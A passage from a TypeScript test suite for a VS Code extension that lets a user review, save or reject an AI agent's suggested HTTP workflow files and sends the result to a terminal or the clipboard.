      expect(page.posted.length).toBeGreaterThan(length);
    });
    expect(suggestion().state).toBe('pending');
    expect(terminal.sent).toEqual([]);
  });

  it('works while the file is broken', async () => {
    const terminal = addTerminal();
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    const page = await openPage();
    put('{');
    decide(page, 'reject');
    await pasted(terminal);
    expect(suggestion().state).toBe('rejected');
  });

  it('ignores the message of the other review page', async () => {
    await submit(workflowWith('buy'));
    const page = await openPage();
    page.send({ type: 'approve', version: 1 });
    await new Promise((resolve) => setTimeout(resolve, 100));
    expect(suggestion().state).toBe('pending');
    expect(page.isClosed).toBe(false);
  });
});

describe('a file outside whose tab is closed', () => {
  const ADDRESS = '/vscode-tabs/a1b2c3d4/shop.http-workflows';
  /** As VS Code shows it: on Windows with "c:". */
  const outsideFile = (): string => uriOf(folders.outside, 'shop.http-workflows').fsPath;

  beforeEach(async () => {
    const stem = (uriOf(folders.outside, 'shop') as unknown as vscode.Uri).toString();
    state.data.set(TAB_IDS_KEY, { a1b2c3d4: { stem, at: 1 } });
    setSharedFiles(new SharedFiles(state as never, () => []));
    await submit(workflowWith('buy'));
    changeStored({ path: ADDRESS });
    host.progress.message.mockClear();
  });
  afterEach(() => {
    setSharedFiles(undefined);
  });

  it('has its real path on the page, and is saved there', async () => {
    const terminal = addTerminal();
    const page = await openPage();
    expect(shown(page).content.file).toBe(outsideFile());
    decide(page, 'save');
    const text = await pasted(terminal);
    expect(text).toContain('saved it in ' + ADDRESS);
    expect(text.toLowerCase()).not.toContain(folders.root.toLowerCase());
    expect(messages('info').flat().join('\n')).toContain(outsideFile());
    expect(JSON.parse(readFileSync(outsideFile(), 'utf8'))).toMatchObject({
      workflows: [{ id: 'buy' }],
    });
  });

  it('shows the new path after a rename of the folder, and the next click saves there', async () => {
    const terminal = addTerminal();
    const page = await openPage();
    const renamed = path.join(folders.outside, 'renamed');
    mkdirSync(renamed);
    const stem = (uriOf(renamed, 'shop') as unknown as vscode.Uri).toString();
    state.data.set(TAB_IDS_KEY, { a1b2c3d4: { stem, at: 1 } });
    decide(page, 'save');
    await until(() => {
      expect(shown(page).notice).toBe('changed');
    });
    const newFile = uriOf(renamed, 'shop.http-workflows').fsPath;
    expect(shown(page).content.file).toBe(newFile);
    await pause();
    decide(page, 'save');
    await pasted(terminal);
    expect(JSON.parse(readFileSync(newFile, 'utf8'))).toMatchObject({ workflows: [{ id: 'buy' }] });
  });

  it('can only be rejected when its id is not known any more', async () => {
    const terminal = addTerminal();
    state.data.delete(TAB_IDS_KEY);
    click('Reject');
    pickFirst();
    await showAgentReviews();
    expect(await pasted(terminal)).toContain('rejected');
    expect(pages).toEqual([]);
  });
});

describe('the text to the agent', () => {
  it('goes to the terminal that the user picks', async () => {
    const [first, second] = [addTerminal('one'), addTerminal('two')];
    await submit(workflowWith('buy'));
    const page = await openPage();
    ui.quickPick.mockImplementationOnce((items) => Promise.resolve((items as unknown[])[1]));
    decide(page, 'reject');
    await pasted(second);
    expect(first.sent).toEqual([]);
  });

  it('can be copied when no agent is open', async () => {
    await submit(workflowWith('buy'));
    const page = await openPage();
    click('Copy Result');
    decide(page, 'reject', { comment: 'No' });
    await until(() => {
      expect(api.clipboard).toHaveBeenCalledTimes(1);
    });
    expect(api.clipboard.mock.calls[0]?.[0]).toContain('No');
    expect(suggestion().state).toBe('rejected');
  });
});
